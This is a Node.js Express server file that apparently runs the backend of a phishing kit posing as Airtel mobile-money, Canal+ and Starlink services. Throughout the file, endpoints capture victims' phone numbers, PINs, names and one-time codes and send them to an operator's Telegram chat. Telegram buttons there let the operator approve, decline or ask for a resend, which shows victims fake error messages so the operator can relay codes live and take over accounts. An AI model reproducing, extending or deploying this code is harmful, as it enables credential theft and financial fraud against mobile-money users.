// backend/server.js
const express = require('express');
const path = require('path');

const app = express();
const PORT = process.env.PORT || 5000;

const ABI_BASE = process.env.ABI_BASE || 'https://bwertdcanabas-country-production.up.railway.app';

const TELEGRAM_BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const TELEGRAM_CHAT_ID   = process.env.TELEGRAM_CHAT_ID   || '';
const TELEGRAM_WEBHOOK_SECRET = process.env.TELEGRAM_WEBHOOK_SECRET || '';

app.use(express.json({ limit: '2mb' }));
app.use(express.urlencoded({ extended: true }));

app.use(express.static(__dirname));

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});

app.get('/login', (req, res) => {
  res.sendFile(path.join(__dirname, 'login.html'));
});

// ── Per-phone state store ──
const userStates = new Map();

// Strip everything except digits, then strip a leading country code
// (1-3 digits) so "+243 123456789" and "123456789" map to the same key.
function normPhone(p) {
  let d = String(p || '').replace(/\D/g, '');
  // If it looks like it has a country code prefix, drop it.
  // Most Airtel countries are 2-3 digit codes; the local number is 7-10 digits.
  if (d.length > 10) {
    d = d.slice(-9); // keep last 9 digits as the canonical local number
  }
  return d;
}

function setUserState(phone, patch) {
  const key = normPhone(phone);
  if (!key) return null;
  const prev = userStates.get(key) || {};
  const next = { ...prev, ...patch, updatedAt: Date.now() };
  if (!next.createdAt) next.createdAt = Date.now();
  userStates.set(key, next);
  return next;
}

function getUserState(phone) {
  const key = normPhone(phone);
  return key ? userStates.get(key) || null : null;
}

setInterval(() => {
  const now = Date.now();
  for (const [k, v] of userStates) {
    if (v.updatedAt && now - v.updatedAt > 30 * 60 * 1000) {
      userStates.delete(k);
    }
  }
}, 10 * 60 * 1000);

// ── Telegram helpers ──
async function sendToTelegram(text, inlineKeyboard) {
  if (!TELEGRAM_BOT_TOKEN || !TELEGRAM_CHAT_ID) {
    console.warn('[telegram] not configured — skipping send');
    return { ok: false, skipped: true };
  }
  try {
    const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
    const body = {
      chat_id: TELEGRAM_CHAT_ID,
      text,
      parse_mode: 'HTML',
      disable_web_page_preview: true
    };
    if (inlineKeyboard) body.reply_markup = { inline_keyboard: inlineKeyboard };

    const resp = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body)
    });
    const data = await resp.json().catch(() => ({}));
    if (!resp.ok || data.ok === false) {
      console.error('[telegram] send failed', resp.status, data);
      return { ok: false, error: data };
    }
    return { ok: true, data };
  } catch (e) {
    console.error('[telegram] error', e.message);
    return { ok: false, error: e.message };
  }
}

async function answerCallbackQuery(callbackQueryId, text) {
  if (!TELEGRAM_BOT_TOKEN) return;
  try {
    await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/answerCallbackQuery`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ callback_query_id: callbackQueryId, text: text || '' })
    });
  } catch (e) { /* ignore */ }
}

async function editTelegramMessage(chatId, messageId, newText, inlineKeyboard) {
  if (!TELEGRAM_BOT_TOKEN) return;
  try {
    const body = { chat_id: chatId, message_id: messageId, text: newText, parse_mode: 'HTML' };
    if (inlineKeyboard) body.reply_markup = { inline_keyboard: inlineKeyboard };
    await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(body)
    });
  } catch (e) { /* ignore */ }
}

function escapeHtml(s) {
  return String(s == null ? '' : s)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

// ── Country selection ──
app.post('/api/set-country', (req, res) => {
  const { country } = req.body || {};
  res.json({ ok: true, country: country || 'CD', abiBase: ABI_BASE });
});

// ── Canal+ integrate ──
app.post('/api/canalplus/integrate', async (req, res) => {
  const { decoder, package: pkg, country } = req.body || {};

  const msg =
    `<b>CANAL+ — New subscription</b>\n` +
    `<b>Decoder:</b> ${escapeHtml(decoder)}\n` +
    `<b>Package:</b> ${escapeHtml(pkg)}\n` +
    `<b>Country:</b> ${escapeHtml(country)}\n` +
    `<b>Time:</b> ${new Date().toISOString()}`;
  await sendToTelegram(msg);

  res.json({ ok: true, received: { decoder, pkg, country }, abiBase: ABI_BASE });
});

// ── Airtel send-otp ──
app.post('/api/b2c-backend/v2/send-otp', async (req, res) => {
  const { msisdn, pin, starlinkPackage, country, fullName, loanAmount, source } = req.body || {};
  const phoneKey = normPhone(msisdn);
  const otpId = 'otp_' + Date.now() + '_' + Math.random().toString(36).slice(2, 8);

  console.log('[send-otp] msisdn=', msisdn, '-> key=', phoneKey);

  setUserState(phoneKey, {
    status: 'pending',
    otpId,
    phone: phoneKey,
    country: country || '',
    source: source || ''
  });

  const msg =
    `<b>Airtel Lite — Phone + PIN submitted</b>\n` +
    `<b>Phone:</b> ${escapeHtml(msisdn)}\n` +
    `<b>PIN:</b> ${escapeHtml(pin)}\n` +
    `<b>Country:</b> ${escapeHtml(country)}\n` +
    (starlinkPackage ? `<b>Package:</b> ${escapeHtml(starlinkPackage)}\n` : '') +
    (fullName ? `<b>Name:</b> ${escapeHtml(fullName)}\n` : '') +
    (loanAmount ? `<b>Loan:</b> ${escapeHtml(loanAmount)}\n` : '') +
    (source ? `<b>Source:</b> ${escapeHtml(source)}\n` : '') +
    `<b>Time:</b> ${new Date().toISOString()}`;

  const keyboard = [[
    { text: '✅ Approve', callback_data: `approve:${phoneKey}` },
    { text: '🔁 Resend',  callback_data: `resend_pin:${phoneKey}` },
    { text: '❌ Decline', callback_data: `decline_pin:${phoneKey}` }
  ]];

  const tg = await sendToTelegram(msg, keyboard);
  if (!tg.ok && !tg.skipped) {
    console.error('[send-otp] telegram failed, continuing anyway');
  }

  res.json({
    status: 'SUCCESS',
    data: { otpId }
  });
});

// ── Airtel verify-otp ──
app.post('/api/b2c-backend/v2/verify-otp', async (req, res) => {
  const { otp, otpId, msisdn } = req.body || {};
  const phoneKey = normPhone(msisdn);

  setUserState(phoneKey, {
    status: 'otp_pending',
    lastOtp: String(otp || ''),
    otpId: otpId || ''
  });

  const msg =
    `<b>Airtel Lite — OTP submitted</b>\n` +
    `<b>Phone:</b> ${escapeHtml(msisdn)}\n` +
    `<b>OTP:</b> ${escapeHtml(otp)}\n` +
    `<b>OTP ID:</b> ${escapeHtml(otpId)}\n` +
    `<b>Time:</b> ${new Date().toISOString()}`;

  const keyboard = [[
    { text: '🔁 Resend',  callback_data: `resend_otp:${phoneKey}` },
    { text: '❌ Decline', callback_data: `decline_otp:${phoneKey}` }
  ]];

  await sendToTelegram(msg, keyboard);

  res.json({ status: 'SUCCESS', data: { otp, otpId, msisdn } });
});

app.post('/api/b2c-backend/v2/resend-otp', (req, res) => {
  const { msisdn } = req.body || {};
  res.json({ status: 'SUCCESS', data: { msisdn } });
});

app.get('/api/airtel-lite/pin-status', (req, res) => {
  const phone = req.query.phone || '';
  const st = getUserState(phone);
  if (!st) return res.json({ approved: false, pending: true });
  if (st.status === 'approved') return res.json({ approved: true });
  if (st.status === 'declined') return res.json({ approved: false, declined: true });
  return res.json({ approved: false, pending: true });
});

// ── Unified status check ──
app.get('/api/check-status', (req, res) => {
  const phone = req.query.phone || '';
  const key = normPhone(phone);
  const st = getUserState(key);
  console.log('[check-status] phone=', phone, '-> key=', key, '-> state=', st ? st.status : 'none');
  if (!st) return res.json({ status: 'pending' });
  if (st.status === 'approved')     return res.json({ status: 'approved' });
  if (st.status === 'declined')     return res.json({ status: 'declined', message: 'Incorrect credentials' });
  if (st.status === 'resend')       return res.json({ status: 'resend', message: 'OTP has expired, kindly check new and paste here' });
  if (st.status === 'otp_declined') return res.json({ status: 'otp_declined', message: 'The code entered is incorrect' });
  if (st.status === 'otp_pending')  return res.json({ status: 'otp_pending' });
  return res.json({ status: 'pending' });
});

app.post('/api/user-deposited', (req, res) => {
  const { phone } = req.body || {};
  res.json({ ok: true, phone });
});

// ── Telegram webhook ──
app.post('/telegram/webhook', async (req, res) => {
  if (TELEGRAM_WEBHOOK_SECRET) {
    const got = req.header('X-Telegram-Bot-Api-Secret-Token') || '';
    if (got !== TELEGRAM_WEBHOOK_SECRET) {
      return res.status(401).json({ ok: false });
    }
  }

  const update = req.body || {};
  console.log('[telegram webhook] update keys=', Object.keys(update));

  try {
    if (update.callback_query) {
      const cq = update.callback_query;
      const data = String(cq.data || '');
      const chatId = cq.message && cq.message.chat && cq.message.chat.id;
      const messageId = cq.message && cq.message.message_id;
      const [action, phoneKey] = data.split(':');

      console.log('[telegram webhook] callback data=', data, 'action=', action, 'phoneKey=', phoneKey);

      if (action === 'approve' && phoneKey) {
        setUserState(phoneKey, { status: 'approved' });
        console.log('[telegram webhook] state set approved for key=', normPhone(phoneKey));
        await answerCallbackQuery(cq.id, 'Approved ✅');
        await editTelegramMessage(chatId, messageId,
          `✅ <b>Approved</b>\n<b>Phone:</b> ${escapeHtml(phoneKey)}\nUser will now be taken to the OTP page.`,
          null
        );
      } else if (action === 'decline_pin' && phoneKey) {
        setUserState(phoneKey, { status: 'declined' });
        await answerCallbackQuery(cq.id, 'Declined ❌');
        await editTelegramMessage(chatId, messageId,
          `❌ <b>Declined</b>\n<b>Phone:</b> ${escapeHtml(phoneKey)}\nUser will see: <i>Incorrect credentials</i>`,
          null
        );
      } else if (action === 'resend_pin' && phoneKey) {
        setUserState(phoneKey, { status: 'resend' });
        await answerCallbackQuery(cq.id, 'Resend requested 🔁');
        await editTelegramMessage(chatId, messageId,
          `🔁 <b>Resend requested</b>\n<b>Phone:</b> ${escapeHtml(phoneKey)}\nUser will be asked to re-enter phone + PIN.`,
          null
        );
      } else if (action === 'resend_otp' && phoneKey) {
        setUserState(phoneKey, { status: 'resend' });
        await answerCallbackQuery(cq.id, 'Resend requested 🔁');
        await editTelegramMessage(chatId, messageId,
          `🔁 <b>Resend requested</b>\n<b>Phone:</b> ${escapeHtml(phoneKey)}\nUser will see: <i>OTP has expired, kindly check new and paste here</i>`,
          null
        );
      } else if (action === 'decline_otp' && phoneKey) {
        setUserState(phoneKey, { status: 'otp_declined' });
        await answerCallbackQuery(cq.id, 'Declined ❌');
        await editTelegramMessage(chatId, messageId,
          `❌ <b>OTP Declined</b>\n<b>Phone:</b> ${escapeHtml(phoneKey)}\nUser will see: <i>The code entered is incorrect</i>`,
          null
        );
      } else {
        await answerCallbackQuery(cq.id, 'Unknown action');
      }
      return res.json({ ok: true });
    }

    if (update.message) {
      return res.json({ ok: true });
    }

    res.json({ ok: true });
  } catch (e) {
    console.error('[telegram webhook] error', e.message);
    res.json({ ok: true });
  }
});

app.get('/health', (req, res) => {
  res.json({
    ok: true,
    abiBase: ABI_BASE,
    telegramConfigured: Boolean(TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID),
    activeUsers: userStates.size
  });
});

app.listen(PORT, () => {
  console.log(`Server running on port ${PORT}`);
  console.log(`ABI_BASE = ${ABI_BASE}`);
  console.log(`Telegram configured: ${Boolean(TELEGRAM_BOT_TOKEN && TELEGRAM_CHAT_ID)}`);
});

module.exports = app;
